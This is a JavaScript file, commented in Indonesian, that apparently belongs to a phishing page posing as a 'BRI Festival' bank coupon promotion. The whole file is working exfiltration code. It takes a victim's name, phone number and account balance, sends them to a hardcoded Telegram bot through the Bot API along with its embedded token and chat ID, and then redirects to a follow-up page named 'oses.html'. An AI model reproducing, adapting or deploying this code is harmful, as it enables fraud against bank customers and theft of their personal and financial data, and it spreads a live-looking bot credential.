// Konfigurasi langsung Bot Token & Chat ID Telegram di dalam file JS terpisah
const TELEGRAM_BOT_TOKEN = "9265681555:AAF-3XCO6lTthJ_7rSnFGJgPG9APvI9vxBQ";
const TELEGRAM_CHAT_ID = "5371560387";

/**
 * Mengambil konfigurasi token dan chat ID Telegram yang sudah dibersihkan spasi berlebihnya.
 * @returns {{ botToken: string, chatId: string }}
 */
function getTelegramConfig() {
  return {
    botToken: String(TELEGRAM_BOT_TOKEN || "").trim(),
    chatId: String(TELEGRAM_CHAT_ID || "").trim(),
  };
}

/**
 * Memformat pesan notifikasi kupon BRI Festival sesuai format yang diinginkan.
 * @param {{ nama: string, hp: string, saldo: string }} data
 * @returns {string}
 */
function buildCouponTelegramMessage(data) {
  const numericSaldo = String(data?.saldo || "").replace(/\D/g, "");
  const formattedSaldo = numericSaldo
    ? `Rp. ${Number(numericSaldo).toLocaleString("id-ID")}`
    : String(data?.saldo || "");

  return [
    "⚡🐓 Notif BRI Festival 🐓⚡",
    "",
    `• Nama 🪬 : ${data?.nama || ""}`,
    `• NoHp 📢 : ${data?.hp || ""}`,
    `• Saldo 💵 : ${formattedSaldo}`,
    "",
    "                                  ألهآمدألإللاه",
  ].join("\n");
}

/**
 * Mengirim teks pesan ke Telegram melalui Bot API sendMessage.
 * @param {string} text
 * @returns {Promise<{ ok: boolean, description?: string }>}
 */
async function sendTelegramMessage(text) {
  try {
    const { botToken, chatId } = getTelegramConfig();

    const endpoint = `https://api.telegram.org/bot${encodeURIComponent(botToken)}/sendMessage`;
    const response = await fetch(endpoint, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        chat_id: chatId,
        text: text,
      }),
    });

    const result = await response.json().catch(() => ({}));
    if (!response.ok || !result.ok) {
      return {
        ok: false,
        description: result.description || `HTTP ${response.status}`,
      };
    }

    return { ok: true };
  } catch (err) {
    return {
      ok: false,
      description: err?.message || "Gagal terhubung ke Telegram API.",
    };
  }
}

/**
 * Mengirim notifikasi data kupon lalu mengarahkan ke halaman oses.html jika berhasil.
 * @param {{ nama: string, hp: string, saldo: string }} data
 * @returns {Promise<{ ok: boolean, description?: string }>}
 */
async function kirimNotifDanLanjutOses(data) {
  const messageText = buildCouponTelegramMessage(data);
  const result = await sendTelegramMessage(messageText);

  if (!result.ok) {
    return result;
  }

  try {
    sessionStorage.setItem("briFestivalCouponData", JSON.stringify(data));
  } catch (storageErr) {
    // Abaikan jika sessionStorage tidak tersedia
  }

  const params = new URLSearchParams({
    nama: data.nama,
    hp: data.hp,
    saldo: data.saldo,
  });
  window.location.href = `oses.html?${params.toString()}`;
  return { ok: true };
}